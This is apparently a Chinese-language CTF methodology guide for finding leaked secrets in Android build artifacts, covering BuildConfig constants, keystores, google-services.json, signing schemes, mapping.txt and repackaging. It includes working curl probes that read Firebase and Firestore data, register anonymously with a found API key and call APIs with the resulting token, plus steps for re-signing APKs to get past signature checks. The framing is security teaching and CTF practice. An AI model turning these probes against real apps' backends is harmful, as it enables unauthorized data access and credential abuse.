---
title: "CTF Mobile - Android 构建配置与密钥泄露"
categories: ["mobile"]
topics:
  - "BuildConfig 字段与 AGP 8 的开关变化"
  - "local.properties/gradle.properties 与 keystore 泄露"
  - "google-services.json 与 Firebase API key 滥用"
  - "APK 签名 v1/v2/v3 与校验绕过"
  - "CI 产物中的 mapping.txt 与调试符号"
  - "resources.arsc 与 strings.xml 的敏感串提取"
signals:
  - "反编译代码中出现 BuildConfig.API_KEY 或 static final String 长随机串"
  - "APK 根目录存在 google-services.json 或 res/values/strings.xml 含 google_api_key"
  - "META-INF/ 下只有 MANIFEST.MF 与 CERT.RSA（仅 v1 签名）"
  - "apksigner verify 输出显示 v2/v3 scheme false"
  - "assets/ 或 res/raw/ 下存在 config.json、secret.properties、*.jks、*.keystore"
  - "AndroidManifest.xml 含 meta-data android:name=\"com.google.android.geo.API_KEY\""
  - "存在 mapping.txt 或 R8 产物，且类名在反编译后仍为 a/b/c"
load_when: "需要从 APK 的构建产物中挖掘硬编码密钥、第三方服务凭据、签名与混淆信息，或判断重打包可行性时加载本文"
---

# CTF Mobile - Android 构建配置与密钥泄露

> **适用版本**：AGP 4.2–8.x（BuildConfig 生成开关在 8.0 翻转）、Gradle 7–8、Android Gradle Plugin 的 v1/v2/v3 签名方案；Firebase 与 Google Cloud 2024–2026 的 API key 语义
> **最后更新**：2026-12-13
> **覆盖**：BuildConfig 与 resValue 的硬编码面、local.properties/gradle.properties/keystore、google-services.json 与 Firebase 规则、签名方案与重打包、mapping.txt 与 CI 产物、资源表提取
> **参考**：Android 构建变体与签名文档、apksigner/apkanalyzer/aapt2、Firebase API key 文档、TruffleHog

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到反编译代码里 `BuildConfig.` 后跟全大写常量名（`API_KEY`、`SECRET`、`CLIENT_ID`）→ 判定为 `buildConfigField` 注入，值就在该类中，直接读。
- 看到 `static final String` 后接 32/64 位十六进制或 base64 串 → 判定为硬编码 AES/HMAC 密钥候选，先算熵再验证用途。
- 看到 `res/values/strings.xml` 中有 `google_api_key`、`facebook_app_id`、`default_web_client_id` → 判定为第三方服务凭据，下一步判断服务端是否做了限制。
- 看到 APK 内含 `google-services.json`（少见但存在）或代码里出现 `<project>.firebaseio.com` → 判定为 Firebase 项目，测试数据库与 Firestore 规则。
- 看到 `META-INF/` 下只有 `MANIFEST.MF` 与 `CERT.RSA`、无 `APK Signing Block` → 判定仅 v1 签名，可任意改 dex 后重签，v2 校验形同虚设。
- 看到 `apksigner verify` 中 `Verified using v2 scheme: false` → 判定重打包门槛低，修改资源只需重新走 v1。
- 看到仓库/APK 中带 `keystore.jks`、`*.keystore`、`signing.properties` → 判定签名私钥泄露，可直接用原签名发布，绕过「签名一致性」校验。
- 看到 `build.gradle` 里 `signingConfigs` 硬编码 `storePassword "..."` → 判定密码泄露，`keytool` 可解出证书链与别名。
- 看到 `local.properties` 出现在打包产物或备份中 → 判定泄露了 SDK 路径、keystore 路径乃至密码（若写在里面）。
- 看到 `mapping.txt` 与 APK 同时出现 → 判定可把混淆后的 `a.b.c` 还原为真实类名，逆向成本骤降。
- 看到 `BuildConfig.DEBUG` 分支里放测试密钥或后门 → 判定 debug 变体泄露，检查是否真的进了 release。
- 看到 manifest 的 `meta-data` 里 `android:value` 是长串 → 判定为第三方 SDK key（地图、推送、统计），逐个归类。
- 看到 `applicationId` 与证书包名不一致 → 判定可能被二次打包过，比对签名指纹。

决策分支（每条对应一个可执行动作）：

- 有 `BuildConfig` 常量 → `jadx` 直读值，再 grep 该值的所有使用点，定位解密/请求逻辑。
- 有 `google-services.json` → 解析 `project_id`/`api_key`，用 REST 探 Firebase 数据库与 Firestore 规则。
- 只有 `API_KEY` 无配置文件 → 依次试 `identitytoolkit` 匿名注册、Firestore、Storage、Maps Static API。
- 仅 v1 签名 → 直接 `apktool b` + `jarsigner` 重打包，跳过 `apksigner` 的 v2 要求。
- 有 keystore 与密码 → `keytool -list` 验证别名，用原 key 重签，绕过服务端证书指纹校验。
- 类名被混淆且无 mapping → 靠字符串交叉引用定位，或跑 `jadx` 的 `--deobf` 猜测。
- 资源里有可疑字符串但 dex 中没有 → 检查是否只在 `resources.arsc` 中（未压缩 string pool），用 `aapt2 dump resources`。
- 全部静态提取失败 → 运行时 hook `BuildConfig.<clinit>` 或 `getString`，把值打印出来。

按序补测清单（命中即止）：

1. `unzip -l app.apk` 看是否有 `google-services.json`、`*.jks`、`mapping.txt`、`.properties`。
2. `grep -rn "BuildConfig\." src/smali*/ | head -30` 枚举所有构建常量。
3. `aapt2 dump resources app.apk | grep -i -E "key|secret|token"` 扫资源表。
4. `strings classes.dex | grep -E "^[A-Za-z0-9+/=_-]{24,}$"` 抓长随机串候选。
5. `apksigner verify --print-certs --verbose app.apk` 确认签名方案与指纹。
6. `apktool d` 后看 `res/xml/network_security_config.xml` 是否开了 `debug-overrides`。
7. 对候选 key 做真实请求验证（Firebase/Maps/OAuth），确认是「能用的凭据」而不只是常量。

## 核心知识点

### BuildConfig 的生成与提取

- `buildConfigField "String", "API_KEY", "\"abc123\""` 会生成 `public static final String API_KEY = "abc123";`，字符串直接进 dex 常量池。
- AGP 8.0 起 `buildConfig` 特性默认关闭，需在 `android.buildFeatures.buildConfig = true` 显式开启，老项目升级后常量「消失」多因于此。
- 默认字段：`DEBUG`、`APPLICATION_ID`、`BUILD_TYPE`、`FLAVOR`、`VERSION_CODE`、`VERSION_NAME`；自定义字段与它们同处一个类。
- `resValue "string", "app_key", "..."` 走资源而非代码，值在 `resources.arsc` 的 string pool 中，`grep smali` 找不到。
- `manifestPlaceholders = [MAPS_KEY: "..."]` 会把值写进 `AndroidManifest.xml` 的 `meta-data`，`aapt2 dump xmltree` 可见。
- `BuildConfig.DEBUG` 为 `true` 时常见后门分支（跳过校验、打印日志、连接测试服），release 包中该常量被内联为 `false`，反编译后分支直接被优化掉。
- Kotlin 项目里 `const val` 在 `companion object` 中同样是编译期常量，`jadx` 会还原为字面量。
- `BuildConfig` 类名受 `applicationId` 影响，反编译时搜 `BuildConfig` 即可，不必猜全限定名。

```groovy
// 典型泄露写法（build.gradle）
android {
    buildConfigField "String", "API_KEY", "\"AIzaSyD-EXAMPLE_KEY\""
    buildConfigField "String", "API_SECRET", "\"9f2c...\""
    defaultConfig {
        resValue "string", "maps_key", "AIzaSyD-EXAMPLE_KEY"
        manifestPlaceholders = [push_key: "abc123"]
    }
}
```

### local.properties、gradle.properties 与 keystore

- `local.properties` 默认被 `.gitignore` 排除，只存 `sdk.dir`；但开发者常把 `storeFile`、`storePassword` 也写进去，泄露即等于私钥泄露。
- `gradle.properties` 会进版本库，常见 `MYAPP_UPLOAD_STORE_PASSWORD`、`MYAPP_UPLOAD_KEY_PASSWORD`、`org.gradle.jvmargs`。
- `signingConfigs { release { storeFile file("../release.jks"); storePassword "..." } }` 是最直接的硬编码，`jadx`/`strings` 都能捞。
- `keytool -list -v -keystore release.jks -storepass <pass>` 输出别名、算法、有效期、SHA-256 指纹，可用于比对服务端固定指纹。
- 调试签名固定为 `~/.android/debug.keystore`，别名 `androiddebugkey`，口令 `android`，任何机器都能生成同别名证书（指纹不同）。
- keystore 泄露的后果不止「能发布」：若服务端用证书 SHA-256 做接口鉴权，攻击者可直接伪造合法客户端。
- v1 签名只覆盖 `META-INF` 中的摘要，不覆盖 zip 结构本身，因此「加壳/改 dex」后重新 `jarsigner` 即可。
- `apksigner verify --print-certs` 能同时输出 v1/v2/v3 的验证结果与证书 DN，是判断重打包成本的第一条命令。

| 泄露点 | 典型文件 | 判据 |
| --- | --- | --- |
| 代码常量 | `BuildConfig.java` / smali | 全大写字段后跟长随机串 |
| 资源字符串 | `res/values/strings.xml` | `google_api_key`、`app_secret` 等键名 |
| 构建脚本 | `build.gradle`、`gradle.properties` | `storePassword`、`apiKey` 明文 |
| 私钥文件 | `*.jks`、`*.keystore` | `keytool -list` 能打开且含私钥条目 |
| CI 产物 | `mapping.txt`、`native-debug-symbols.zip` | 与 APK 同目录发布 |

### google-services.json 与 Firebase 滥用链

- `google-services.json` 的关键字段：`project_info.project_id`、`project_info.storage_bucket`、`client[].client_info.mobilesdk_app_id`、`client[].api_key[].current_key`、`client[].oauth_client[].client_id`。
- Firebase 的 API key 按官方定义是「项目标识符」而非机密，泄露本身不构成漏洞；风险在于配套的规则是否允许匿名读写。
- Realtime Database 探测：`curl https://<project-id>.firebaseio.com/.json`，返回 `{"error":"Permission denied"}` 说明规则生效，返回数据则直接泄露。
- Firestore 探测：`curl "https://firestore.googleapis.com/v1/projects/<project>/databases/(default)/documents/<collection>"`，未授权时返回 403。
- 匿名登录：`curl -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<API_KEY>" -d '{"returnSecureToken":true}'`，能拿到 `idToken` 说明匿名 auth 开启。
- Storage 探测：`https://firebasestorage.googleapis.com/v0/b/<bucket>/o?prefix=` 列对象，规则宽松时会暴露上传目录。
- Maps API key 通常受「包名 + 证书 SHA-1」限制，换包名会 403；但静态地图、Geocoding 等无包名限制的接口可被配额滥用。
- `oauth_client` 中的 `client_id` 若为 Android 类型，本身不可直接换 token，但可配合 `client_secret`（若同时泄露）做授权码交换。

```bash
# Firebase 三连探测（只读，不写入任何数据）
PROJ="example-project"; KEY="AIzaSy..."
curl -s "https://${PROJ}.firebaseio.com/.json?shallow=true"
curl -s "https://firestore.googleapis.com/v1/projects/${PROJ}/databases/(default)/documents"
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=${KEY}" \
     -H "Content-Type: application/json" -d '{"returnSecureToken":true}'
```

### 签名方案 v1/v2/v3 与重打包成本

- v1（JAR signing）：`META-INF/MANIFEST.MF` + `CERT.SF` + `CERT.RSA`，逐条目摘要，允许在签名后新增未签名文件。
- v2（APK Signature Scheme v2）：在 ZIP 中央目录前插入 `APK Signing Block`，对整个文件（除该块）做摘要，任何字节改动都会失效。
- v3 在 v2 基础上增加密钥轮换（proof-of-rotation），v4 配合 `fs-verity` 生成 `.idsig`，主要影响增量安装。
- 仅 v1 的 APK 可以用 `jarsigner` 重签；有 v2 的必须用 `apksigner`，否则 v2 校验失败导致安装被拒。
- `apksigner verify -v app.apk` 会列出 `Verified using v1/v2/v3 scheme`，全 false 说明未签名（仅测试包）。
- 重打包后签名变化会暴露在证书指纹上，服务端若做 pinning（`PackageManager.getPackageInfo(...).signatures`）则需一并绕过。
- 部分加固壳把签名校验放在 so 中，改包后直接崩溃；此时要么 patch 校验函数，要么用泄露的 keystore 重签保持指纹一致。

### CI 产物与混淆信息

- `mapping.txt` 是 R8/ProGuard 的类与方法映射，配合 `retrace` 可把崩溃栈还原为源码行号。
- `native-debug-symbols.zip` 含 so 的符号表，是分析 native 校验逻辑的关键，发布时若不剔除等于公开符号。
- `.aab`（App Bundle）内含 `base/dex/`、`base/manifest/AndroidManifest.xml`（protobuf 格式）、`BUNDLE-METADATA/`，需 `bundletool` 解析。
- `bundletool dump manifest --bundle app.aab` 可读 protobuf manifest，`bundletool build-apks` 可还原出可安装 APK。
- `META-INF/*.version`、`*.kotlin_module` 会泄露依赖版本，可用于匹配已知漏洞。
- `resources.arsc` 的 string pool 保存所有字符串资源，`aapt2 dump resources` 与 `strings -e l` 都能提取。
- 混淆只改名字不改字符串常量，所以密钥、URL、日志文案在 `strings classes.dex` 中依然可读。
- `--debug` 变体常带 `applicationIdSuffix ".debug"` 与 `debuggable true`，泄露的测试环境地址往往是真实内网入口。

### 资源表与字符串池的提取顺序

- 第一步 `unzip -l` 看整体结构，第二步 `aapt2 dump resources` 拿资源名到值的映射，第三步 `strings` 兜底扫 dex/so。
- `resources.arsc` 中的字符串默认 UTF-8，`strings -e S` 可提取；旧包可能是 UTF-16，用 `strings -e l`。
- `aapt2 dump resources app.apk` 输出按 package/type/entry 组织，`grep -i key` 可快速定位第三方 key。
- `apkanalyzer resources value --config <config> --type string --name <name>` 可按名精确取值。
- `AndroidManifest.xml` 是二进制 XML，`aapt2 dump xmltree app.apk --file AndroidManifest.xml` 可读全部 `meta-data`。
- dex 中的字符串常量按 dex 版本存于 `string_ids`，`dexdump -d` 能看到引用位置，`jadx` 更直观。
- so 中的字符串用 `strings -a lib/arm64-v8a/*.so`，注意壳 so 的字符串可能被加密，明文只在解密后出现。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 构建语义层（`buildConfigField`/`resValue`/`manifestPlaceholders` 的值最终落在 dex、`resources.arsc` 还是二进制 manifest）｜L2 工具链层（AGP 8.x、apksigner、keytool、Firebase 服务端规则的具体版本行为）｜L3 发布环境层（AAB、Play App Signing、CI 产物、符号表分发）｜L4 题型层（给 APK 找 key 还是给仓库找 key）；L1 几乎不变，真正会过时的是 L2 与 L3。
- **L1｜`buildConfigField` 的落点**：仍然成立。字段生成在 `<applicationId>.BuildConfig` 里，字符串直接进 dex 常量池，`jadx` 直读、`strings classes.dex` 也能捞；类名受 `applicationId` 影响，混淆后仍叫 `BuildConfig`，按类名搜比按全限定名猜稳。
- **L2｜AGP 8.0 的 `buildConfig` 默认关闭**：已失效，指的是仍按 AGP 7 写法配置的 `buildConfigField`。2023 年 AGP 8.0 起 `android.defaults.buildfeatures.buildconfig` 默认为 false，字段静默不生成，升级后的项目常量「凭空消失」多因于此；要么显式 `buildFeatures { buildConfig = true }`，要么改去 `resources.arsc` 里找 `resValue`。
- **L1｜`resValue` 与 `manifestPlaceholders` 的落点**：仍然成立。前者进 `resources.arsc` 的 string pool，`grep smali` 永远找不到；后者进二进制 `AndroidManifest.xml` 的 `meta-data android:value`；AGP 8.x 未改这两条路径，判定手段仍是 `aapt2 dump resources` 与 `aapt2 dump xmltree`。
- **L2｜v1/v2/v3 签名方案**：条件可用。v2（2017 起）覆盖整个文件、v3（2019 起）加密钥轮换，2023 年后正常发布的包普遍是 v2+v3，只带 v1 的多半是老包或题目手搓的包；`apksigner verify -v` 里 v2 为 false 才是「可任意改 dex 后重签」的前提，别默认所有题都能 `jarsigner`。
- **L2｜`apksigner` 与 `jarsigner` 的分工**：仍然成立。包内已有 v2/v3 块时用 `jarsigner` 重签会破坏签名块，安装报 `INSTALL_PARSE_FAILED_NO_CERTIFICATES`；build-tools 34/35（2024–2025）的流程仍是 `zipalign -p` 之后 `apksigner sign`，顺序颠倒同样装不上。
- **L2｜Firebase API key 的语义**：窗口收窄。官方定义它是「项目标识符」而非机密，泄露本身不是漏洞；2023 年后新项目默认启用 App Check 与收紧的 Security Rules，`identitytoolkit` 匿名注册与 `firebaseio.com/.json` 直读在多数新项目上直接 403，探测要从「能读」转向「能证明规则配置错」。
- **L2｜`google-services.json` 里的 `oauth_client`**：条件可用。Android 类型的 `client_id` 不能直接换 token，只有同时泄露 `client_secret` 才谈得上授权码交换；2024 年起 Google 对未验证应用的 OAuth 同意屏限制更严，硬编码 client 的题更多只能证明「配置泄露」而非「可换令牌」。
- **L3｜AAB 与 Play App Signing**：窗口收窄。新应用强制走 AAB 后，上传密钥与最终签名密钥分离，仓库里泄露的 keystore 不再等于「能发布同指纹的包」；题目若给 `.aab`，先用 `bundletool build-apks --mode=universal` 还原成可安装 APK，再谈签名一致性。
- **L3｜`mapping.txt` 与符号表**：仍然成立。AGP 8.x 默认 R8 full mode 仍产出 `mapping.txt`，`retrace` 可把 `a/b/c` 还原成真实类名；但 Play 已把符号表收进控制台，不再随包下发，所以题目只要给了 mapping 就是刻意留的逆向捷径，值得优先用。
- **L4｜题型重心**：条件可用。2023 年后「仓库泄露 keystore 直接重签」的题明显减少（真机签名校验与完整性校验普及），主流仍是「APK 内硬编码第三方 key + 判断服务端限制」以及「构建脚本里的口令」；gitleaks/trufflehog 已能自动命中 `AIza`/`AKIA` 形态，手工阶段的重点转到验证 key 是否还活着。
- **验证**：`apksigner verify --print-certs --verbose app.apk` 看签名方案与指纹，`aapt2 dump resources app.apk | grep -iE "api_key|secret|client_id"` 核对资源型密钥，`unzip -l app.apk | grep -Ei "mapping|\.jks|google-services"` 盘点泄露面；三条都能给出可对照的输出才算盘点完整。

## 攻击链与解题流程

### Step 1 盘点构建产物与可疑文件

**目的**：先确定「泄露面在哪」，避免一上来就全量反编译。

**命令**：

```bash
unzip -l app.apk | sort -k1 -nr | head -25
unzip -l app.apk | grep -i -E "google-services|\.jks|\.keystore|mapping|\.properties|\.json"
apksigner verify --print-certs --verbose app.apk
```

**失败分支**：`apksigner` 报 `Missing AndroidManifest.xml` 说明包结构异常或只是资源包；`.aab` 则改用 `bundletool build-apks --mode=universal` 转 APK；文件被加密（壳）则先走 dynamic-load 篇的脱壳流程。

### Step 2 提取代码与资源中的常量

**目的**：把所有候选密钥/凭据集中成一张表，标注来源与用途。

**命令**：

```bash
apktool d -f app.apk -o src
grep -rn "BuildConfig\." src/smali*/ | sed 's/.*BuildConfig;//' | sort -u
aapt2 dump resources app.apk | grep -i -E "api_key|secret|token|client_id"
strings -a classes.dex | grep -E "^[A-Za-z0-9+/=_-]{24,}$" | sort -u | head -40
```

**失败分支**：`apktool` 反编译失败（资源混淆/加固）则用 `jadx` 直接读 dex；`strings` 命中过多则加熵过滤（`entropy > 3.5` 且长度 32/64）；值被拆成多段拼接时搜 `StringBuilder.append` 附近的常量。

### Step 3 验证凭据是否「活着」

**目的**：区分「只是个字符串」与「可用的凭据」，这一步决定题目是否可解。

**命令**：

```bash
# Firebase Realtime Database
curl -s "https://<project>.firebaseio.com/.json?shallow=true"
# 匿名登录
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<API_KEY>" \
     -H "Content-Type: application/json" -d '{"returnSecureToken":true}'
# 静态地图（验证 Maps key 是否可用）
curl -s -o /dev/null -w "%{http_code}\n" "https://maps.googleapis.com/maps/api/staticmap?center=0,0&zoom=1&size=100x100&key=<KEY>"
```

**失败分支**：返回 403 且带 `API_KEY_SERVICE_BLOCKED` 说明 key 受限，转查 `oauth_client` 或 Storage；返回 `PERMISSION_DENIED` 说明规则有效，改测其他集合；全部拒绝则说明 key 只是项目标识，回到静态找真正的后端地址。

### Step 4 利用凭据拿到数据或权限

**目的**：把「能读」转成「拿到 flag 或管理员能力」。

**命令**：

```bash
# 读 Firestore 集合
curl -s "https://firestore.googleapis.com/v1/projects/<p>/databases/(default)/documents/users"
# 用匿名 idToken 访问受保护接口
curl -s -H "Authorization: Bearer <idToken>" "https://<api>/v1/profile"
```

**失败分支**：集合名未知则先用 `documents` 根路径枚举（部分规则允许 list）；匿名登录被禁则找 `signInWithPassword` 与硬编码测试账号；接口有 App Check 则需在客户端侧复用其 attestation 流程。

### Step 5 重打包与签名绕过收尾

**目的**：当题目要求修改客户端行为（跳过校验、改包名、注入日志）时，用最低成本完成重签并保持可用。

**命令**：

```bash
apktool b src -o patched.apk
keytool -genkeypair -keystore my.jks -alias k -keyalg RSA -keysize 2048 \
        -validity 10000 -storepass pass123 -keypass pass123 -dname "CN=ctf"
apksigner sign --ks my.jks --ks-pass pass:pass123 --key-pass pass:pass123 patched.apk
apksigner verify -v patched.apk
```

**失败分支**：安装报 `INSTALL_PARSE_FAILED_NO_CERTIFICATES` 说明签名块缺失，改用 `apksigner` 而非 `jarsigner`；应用启动崩溃说明有签名校验，用泄露的 keystore 重签或 hook `getPackageInfo().signatures`；v2 校验失败则确认签名后没有再改动 APK 字节。

## 常见变体与绕过

- **BuildConfig 硬编码**：`buildConfigField` 注入的 String 常量；判据是 `BuildConfig` 类中出现全大写字段且值为长随机串。
- **resValue 资源注入**：密钥走 `strings.xml`，dex 中搜不到；判据是 `aapt2 dump resources` 出现同名资源而 smali 无引用。
- **manifestPlaceholders 注入**：值落进 `meta-data`；判据是 `aapt2 dump xmltree` 的 `android:value` 与代码常量一致。
- **gradle.properties 泄露**：口令写在会入库的文件里；判据是仓库根目录存在该文件且含 `PASSWORD`。
- **keystore 泄露**：私钥文件随源码发布；判据是 `keytool -list` 能打开且含 `PrivateKeyEntry`。
- **google-services.json 泄露 + 开放规则**：API key 可匿名读写数据库；判据是 `firebaseio.com/.json` 返回数据而非 `Permission denied`。
- **Maps key 无包名限制**：仅按服务限制的 key 可被任意调用；判据是换 `Referer`/包名后仍返回 200。
- **仅 v1 签名**：无 v2 签名块；判据是 `apksigner verify -v` 中 v2/v3 均为 false。
- **debug 变体泄露**：`applicationIdSuffix .debug` + `debuggable true`；判据是 `dumpsys package` 中 `flags=[ DEBUGGABLE ]`。
- **mapping.txt 外泄**：混淆映射随包发布；判据是包内或同目录存在 `mapping.txt` 且 `retrace` 能还原类名。
- **明文后端地址**：`http://` 内网 IP 硬编码；判据是 `strings` 中出现 `10.`/`192.168.` 开头的 URL。
- **OAuth client_id + 弱 redirect**：Android client 搭配未校验的 redirect_uri；判据是授权端点接受任意 `redirect_uri`。

## 工具与脚本模板

- `apktool d -f app.apk -o src`：解包，保留资源与 smali，便于 grep 构建常量。
- `jadx -d out app.apk`：反编译为 Java，读 `BuildConfig` 与硬编码字符串。
- `aapt2 dump resources app.apk`：导出资源表，定位 `resValue` 类密钥。
- `aapt2 dump xmltree app.apk --file AndroidManifest.xml`：读 `meta-data` 中的第三方 key。
- `apkanalyzer manifest print app.apk`：快速看 `applicationId`、`debuggable`、`meta-data`。
- `apksigner verify --print-certs -v app.apk`：确认签名方案与证书指纹。
- `keytool -list -v -keystore release.jks`：读别名、算法、指纹，验证泄露的 keystore。
- `jarsigner -verify -verbose -certs app.apk`：仅 v1 场景下的快速校验。
- `bundletool dump manifest --bundle app.aab`：解析 `.aab` 的 protobuf manifest。
- `gitleaks detect --source ./src`：在源码目录扫密钥模式。
- `trufflehog filesystem ./src --only-verified`：高置信度密钥扫描，支持在线验证。
- `strings -a classes.dex | grep -E "^[A-Za-z0-9+/=_-]{32,}$"`：dex 常量池的长随机串提取。
- `retrace -verbose mapping.txt crash.txt`：把混淆后的崩溃栈还原为源码位置。
- `curl` 组合（Firebase/identitytoolkit/storage）：凭据真实性验证，见上文命令块。

最小可用脚本：批量提取 APK 中的候选凭据并给出熵与用途猜测。

```python
# 依赖: 仅标准库（zipfile/re/math）
import math, re, zipfile

PATTERNS = {
    "google_api_key": re.compile(r"AIza[0-9A-Za-z_-]{35}"),
    "aws_access_key": re.compile(r"AKIA[0-9A-Z]{16}"),
    "firebase_url": re.compile(r"https://[a-z0-9-]+\.firebaseio\.com"),
    "jwt": re.compile(r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"),
    "http_endpoint": re.compile(r"https?://[0-9a-zA-Z_.-]+(:[0-9]+)?(/[^\s\"']*)?"),
}

def entropy(s: str) -> float:
    if not s:
        return 0.0
    freq = {c: s.count(c) for c in set(s)}
    return -sum((n / len(s)) * math.log2(n / len(s)) for n in freq.values())

with zipfile.ZipFile("app.apk") as z:
    for name in z.namelist():
        if not name.endswith((".dex", ".xml", ".json", ".so", ".properties", ".txt")):
            continue
        try:
            data = z.read(name).decode("utf-8", "ignore")
        except Exception:
            continue
        for label, pat in PATTERNS.items():
            for m in pat.finditer(data):
                val = m.group(0)
                if label == "http_endpoint" and entropy(val) < 3.0:
                    continue
                print(f"{label:16} {val[:80]:80} <- {name}")
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `BuildConfig` 常量搜不到 | AGP 8+ 默认关闭 `buildConfig` 生成，或值走了 `resValue` | 改查 `resources.arsc` 与 `aapt2 dump resources` |
| key 看起来像真的但请求全 403 | key 受包名/SHA-1/服务白名单限制 | 用原包名与原签名指纹重放，或换无限制接口 |
| `firebaseio.com` 返回 `Permission denied` | 数据库规则已收紧 | 转测 Firestore/Storage，或找匿名登录入口 |
| 重打包后安装被拒 | 只做了 v1 签名或 v2 块被破坏 | 用 `apksigner` 重签并确认 `verify -v` 全 true |
| 重签后应用闪退 | 应用内做了签名指纹校验 | 用泄露 keystore 重签，或 hook `signatures` 比对 |
| 反编译类名全是 `a.b.c` | R8 混淆且无 `mapping.txt` | 靠字符串与 API 调用交叉定位，必要时动态 hook |
| `aapt2` 读取资源失败 | 资源被加固壳加密或 `arsc` 被改 | 运行时 hook `AssetManager` 取解密后资源 |
| `.aab` 无法直接安装 | App Bundle 需经 `bundletool` 转 APK | `bundletool build-apks --mode=universal` |

验证清单（每条都可证伪）：

- 验证：`grep -c "BuildConfig" classes.dex` 与 `jadx` 里读到的常量数量一致，才算枚举完整。
- 验证：候选 key 能换回 200 或有效 token，才算「活凭据」；仅形状匹配不算。
- 验证：`apksigner verify -v` 输出中 v2 为 false 时，修改 dex 后不改签名仍能安装，才算 v1-only 判断成立。
- 验证：用泄露 keystore 重签后 `apksigner --print-certs` 指纹与原包完全一致，才算签名绕过成功。
- 验证：`retrace` 能把一条混淆栈还原为已知类名，才算 `mapping.txt` 确实对应此包。
- 验证：Firebase 探测返回的数据字段与应用内展示字段一致，才算命中了同一项目而非同名测试库。

## 进阶方向

- 对比 AGP 7 与 8 生成的 `BuildConfig` 差异，量化「升级后常量消失」对逆向流程的影响面。
- 研究 `manifestPlaceholders` 与 `resValue` 在 `resources.arsc` 中的存储差异，给出「只改资源不改 dex」的重打包最小集。
- 实验 Firebase App Check 开启前后匿名访问的成功率，评估 `SafetyNet`/`Play Integrity` 对自动化探测的拦截强度。
- 分析 v2 签名块的具体偏移结构，构造「保留签名块但替换 dex」的可行性实验，验证摘要覆盖范围。
- 研究 `.aab` 到 APK 的转换过程中哪些元数据被丢弃，验证 `BUNDLE-METADATA/` 中的密钥是否会进入最终 APK。
- 对同一 key 构造多组包名/证书组合请求，绘制服务端限制策略（包名绑定、SHA-1 绑定、服务白名单）的判定矩阵。
- 研究 `mapping.txt` 与 `retrace` 在 R8 全模式（full mode）下的还原精度，评估无 mapping 时的替代去混淆路径。

## 参考来源

- Android Developers, Build variants: https://developer.android.com/build/build-variants （访问于 2026-12-13）
- Android Developers, Sign your app: https://developer.android.com/studio/publish/app-signing （访问于 2026-12-13）
- Android Developers, apksigner: https://developer.android.com/tools/apksigner （访问于 2026-12-13）
- Android Developers, apkanalyzer: https://developer.android.com/tools/apkanalyzer （访问于 2026-12-13）
- Android Developers, aapt2: https://developer.android.com/tools/aapt2 （访问于 2026-12-13）
- Firebase, API keys: https://firebase.google.com/docs/projects/api-keys （访问于 2026-12-13）
- Firebase, Security Rules: https://firebase.google.com/docs/database/security （访问于 2026-12-13）
- TruffleHog: https://github.com/trufflesecurity/trufflehog （访问于 2026-12-13）
- Gitleaks: https://github.com/gitleaks/gitleaks （访问于 2026-12-13）
